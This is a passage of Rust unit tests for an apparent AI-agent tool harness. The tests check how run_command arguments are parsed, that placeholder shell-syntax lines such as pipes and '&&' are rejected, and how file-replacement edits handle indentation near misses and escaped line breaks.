        // Seen in real use: a quick model put the command in "input", as text.
        let parse = |args: Value| {
            let input = text_field(&args, "input").unwrap_or_default();
            parse_mutation("run_command", &args, &input)
        };
        let want = Ok(Mutation::Run {
            command: ["python3", "-m", "pytest"].map(String::from).to_vec(),
        });
        for args in [
            serde_json::json!({"input": "python3 -m pytest"}),
            serde_json::json!({"command": "python3 -m  pytest", "input": ""}),
            serde_json::json!({"input": ["python3", "-m", "pytest"]}),
            serde_json::json!({"command": ["python3", "-m", "pytest"]}),
        ] {
            assert_eq!(parse(args), want);
        }
        for line in [
            "",
            "a && b",
            "a | b",
            "echo $HOME",
            "sh -c 'x y'",
            "a > b",
            "a\nb",
        ] {
            let error = parse(serde_json::json!({ "command": line })).unwrap_err();
            assert!(error.contains("for example"), "{line}: {error}");
        }
    }

    #[test]
    fn an_edit_shows_the_lines_and_a_near_miss_shows_the_right_text() {
        // Seen in real use: a quick model left out the spaces at the start of the lines.
        let d = tempfile::tempdir().unwrap();
        fs::write(
            d.path().join("a.py"),
            "def f(x):\n    return g(x)\n\nend = 1\n",
        )
        .unwrap();
        let edit = |old: &str, new: &str| Mutation::Replace {
            path: "a.py".into(),
            old: old.into(),
            new: new.into(),
        };
        let shown = apply(
            d.path(),
            &edit("return g(x)", "if x:\n    return 0\nreturn 1"),
        );
        assert_eq!(
            shown.unwrap(),
            "Changed a.py. These lines are now:\ndef f(x):\n    if x:\n    return 0\nreturn 1\n"
        );
        let miss = check_mutation(d.path(), &edit("if x:\nreturn 0", "y")).unwrap_err();
        assert!(
            miss.ends_with("exactly this:\n    if x:\n    return 0"),
            "{miss}"
        );
        let none = check_mutation(d.path(), &edit("nothing like it", "y")).unwrap_err();
        assert!(none.contains("The file is now:\ndef f(x):"), "{none}");
        // Line breaks written as two characters.
        let odd = edit("def f(x):\\n    if x:", "def f(y):\\n    if y:");
        assert!(check_mutation(d.path(), &odd).is_err());
        let fixed = with_real_line_breaks(d.path(), odd);
        assert_eq!(fixed, edit("def f(x):\n    if x:", "def f(y):\n    if y:"));
        // Text that is in the file as written is left alone.
        fs::write(d.path().join("a.py"), "print('a\\nb')\n").unwrap();
        let same = edit("a\\nb", "a\\nc");
        assert_eq!(with_real_line_breaks(d.path(), same.clone()), same);
    }
}
